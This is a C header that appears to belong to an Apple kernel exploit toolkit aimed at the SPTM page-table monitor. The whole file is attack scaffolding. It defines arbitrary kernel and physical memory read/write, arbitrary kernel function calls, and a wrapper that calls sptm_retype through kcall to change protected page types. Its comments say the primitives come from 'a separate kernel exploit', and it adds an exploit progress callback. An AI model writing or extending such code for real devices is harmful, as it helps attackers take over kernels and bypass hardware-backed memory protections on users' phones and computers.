#ifndef PRIMITIVES_H
#define PRIMITIVES_H

#include "sptm_offsets.h"
#include <mach/mach.h>

// ============================================================
//  Kernel Execution Primitives
//  These must be provided by a separate kernel exploit.
//  The interface is abstract — plug in any kexec backend.
// ============================================================

typedef struct {
    // Physical memory read/write
    uint64_t (*phys_read64)(uint64_t paddr);
    uint32_t (*phys_read32)(uint64_t paddr);
    void     (*phys_write64)(uint64_t paddr, uint64_t value);
    void     (*phys_write32)(uint64_t paddr, uint32_t value);
    void     (*phys_read_buf)(uint64_t paddr, void *buf, size_t len);
    void     (*phys_write_buf)(uint64_t paddr, const void *buf, size_t len);

    // Virtual memory read/write (kernel VA)
    uint64_t (*kread64)(uint64_t kaddr);
    uint32_t (*kread32)(uint64_t kaddr);
    void     (*kwrite64)(uint64_t kaddr, uint64_t value);
    void     (*kwrite32)(uint64_t kaddr, uint32_t value);
    void     (*kread_buf)(uint64_t kaddr, void *buf, size_t len);
    void     (*kwrite_buf)(uint64_t kaddr, const void *buf, size_t len);

    // Kernel function call (arbitrary kexec)
    uint64_t (*kcall)(uint64_t func, uint64_t x0, uint64_t x1,
                      uint64_t x2, uint64_t x3, uint64_t x4,
                      uint64_t x5, uint64_t x6, uint64_t x7);

    // Address translation
    uint64_t (*kvtophys)(uint64_t kva);
    uint64_t (*phystokv)(uint64_t pa);

    // IOSurface helpers (for GPU mapping in F1)
    uint32_t (*iosurface_create)(uint32_t width, uint32_t height);
    uint64_t (*iosurface_get_paddr)(uint32_t surface_id);
    void     (*iosurface_destroy)(uint32_t surface_id);

    // Validation
    bool initialized;
    uint64_t kernel_slide;
    uint64_t kernel_base;
} kexec_primitives_t;

// Global primitives instance — set by backend
extern kexec_primitives_t g_kexec;

// Validate all required function pointers are set and kernel base is readable
bool primitives_validate(void);

// --- Convenience Wrappers ---

static inline uint64_t phys_read64(uint64_t pa) {
    return g_kexec.phys_read64(pa);
}

static inline void phys_write64(uint64_t pa, uint64_t val) {
    g_kexec.phys_write64(pa, val);
}

static inline uint64_t kread64(uint64_t va) {
    return g_kexec.kread64(va);
}

static inline void kwrite64(uint64_t va, uint64_t val) {
    g_kexec.kwrite64(va, val);
}

static inline uint64_t kcall(uint64_t fn, uint64_t a0, uint64_t a1,
                             uint64_t a2, uint64_t a3) {
    return g_kexec.kcall(fn, a0, a1, a2, a3, 0, 0, 0, 0);
}

// --- SPTM Call Gate (GL1 → GL2) ---
// sptm_retype: called from XNU kernel context via SMC
static inline uint64_t sptm_retype(uint64_t paddr, uint8_t old_type,
                                    uint8_t new_type, uint64_t params) {
    // Route through kernel's SPTM dispatch
    // XNU provides sptm_retype() as a kernel function
    return g_kexec.kcall(SPTM_RETYPE_VA, paddr,
                         (uint64_t)old_type, (uint64_t)new_type,
                         params, 0, 0, 0, 0);
}

// --- Status Callback ---
typedef void (*exploit_status_cb)(const char *stage, const char *message, int progress);
extern exploit_status_cb g_status_cb;

// --- os_log for USB diagnostics (Console.app / `log stream`) ---
// Subsystem: com.sptm.research
// Filter:    log stream --predicate 'subsystem == "com.sptm.research"' --level debug
#include <os/log.h>
os_log_t sptm_os_log(void);

static inline void status_update(const char *stage, const char *msg, int pct) {
    os_log(sptm_os_log(), "[%{public}s] (%d%%) %{public}s", stage, pct, msg);
    if (g_status_cb) g_status_cb(stage, msg, pct);
}

// Direct os_log with format — for detailed diagnostics
#define SPTM_LOG(fmt, ...) os_log(sptm_os_log(), fmt, ##__VA_ARGS__)
#define SPTM_LOG_ERROR(fmt, ...) os_log_error(sptm_os_log(), fmt, ##__VA_ARGS__)
#define SPTM_LOG_DEBUG(fmt, ...) os_log_debug(sptm_os_log(), fmt, ##__VA_ARGS__)

#endif // PRIMITIVES_H
